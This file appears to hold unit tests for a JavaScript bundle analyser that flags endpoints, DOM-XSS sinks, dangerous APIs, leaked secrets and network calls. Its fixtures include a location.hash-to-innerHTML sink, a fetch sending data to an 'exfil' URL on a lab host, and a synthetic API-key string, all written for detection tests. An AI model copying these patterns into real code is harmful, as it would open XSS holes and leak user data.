// Unit tests for src/jsanalyse.ts (JS bundle analysis + runtime instrumentation).
const jsa = require("../dist/jsanalyse.js");

function mk() {
  let pass = 0, fail = 0;
  const check = (name, cond, extra = "") => {
    console.log(`${cond ? "PASS" : "FAIL"}  ${name}${extra ? "  — " + extra : ""}`);
    cond ? pass++ : fail++;
  };
  return { check, tally: () => ({ pass, fail }) };
}

module.exports = function run() {
  const { check, tally } = mk();

  const code = `
    var api = "https://api.lab.test/v1/users";
    var local = "/api/items?id=1";
    const helper = require("lodash/get");
    import x from "react-dom";
    var hash = location.hash.slice(1);
    document.getElementById("out").innerHTML = hash;
    eval("console.log(1)");
    fetch("https://api.lab.test/v1/exfil?d=" + hash);
    localStorage.setItem("seen", hash);
    //# sourceMappingURL=bundle.js.map
  `;
  const a = jsa.analyseJsBundle(code, "bundle.js");
  check("extracts remote endpoint", a.endpoints.includes("https://api.lab.test/v1/users"));
  check("extracts api endpoint", a.endpoints.some((e) => e.startsWith("/api/items")));
  check("extracts require dep", a.dependencies.includes("lodash/get"));
  check("extracts import dep", a.dependencies.includes("react-dom"));
  check("detects innerHTML sink", a.domSinkHits.some((d) => d.sink === "innerHTML"));
  check("detects eval sink", a.dangerousApis.includes("eval"));
  check("sink records DOM sources", a.domSinkHits.some((d) => d.sources.includes("location.hash")));
  check("dom xss surface flagged", a.domXssSurface === true);
  check("sourcemap ref captured", a.sourcemapRefs.includes("bundle.js.map"));

  const clean = jsa.analyseJsBundle('var a=1;console.log(a);', "clean.js");
  check("clean bundle has no surface", clean.domXssSurface === false && clean.domSinkHits.length === 0);

  // secrets pass-through
  const withSecret = jsa.analyseJsBundle('var t="' + ("sk-ant-api03-" + "AbCdEf1234567890AbCdEf1234567890") + '";', "s.js");
  check("secrets discovered via hunter", withSecret.secrets.some((s) => s.provider === "Anthropic API key"));

  // runtime instrumentation
  const trace = jsa.instrumentJsBundle(`
    var h = location.hash;
    fetch("https://api.lab.test/collect?d=1");
    document.write("<b>x</b>");
    localStorage.setItem("k", "v");
    window.thing = 1;
  `);
  check("runtime: ran to completion", trace.ranToCompletion === true);
  check("runtime: fetch recorded", trace.networkCalls.some((n) => n.kind === "fetch" && /collect/.test(n.target)));
  check("runtime: sink recorded", trace.sinkCalls.some((s) => s.sink === "document.write"));
  check("runtime: storage write recorded", trace.storageWrites.some((s) => s.store === "localStorage" && s.key === "k"));

  const boom = jsa.instrumentJsBundle("throw new Error('kaboom');", { timeoutMs: 500 });
  check("runtime: errors captured not fatal", boom.ranToCompletion === false && boom.errors.length > 0);

  const loop = jsa.instrumentJsBundle("while(true){}", { timeoutMs: 300 });
  check("runtime: infinite loop timed out", loop.ranToCompletion === false && loop.ms < 3000);

  // dependency extraction
  const deps = jsa.extractDeclaredDeps('{"dependencies":{"express":"4.18.2","lodash":"4.17.21"},"devDependencies":{"jest":"29.0.0"}}', "npm");
  check("npm deps extracted", deps.length === 3 && deps.some((d) => d.name === "express" && d.version === "4.18.2"));
  const cdeps = jsa.extractDeclaredDeps('{"require":{"phpunit/phpunit":"^9.0"}}', "composer");
  check("composer deps extracted", cdeps.length === 1 && cdeps[0].name === "phpunit/phpunit");
  check("invalid manifest tolerated", jsa.extractDeclaredDeps("not json").length === 0);

  return tally();
};
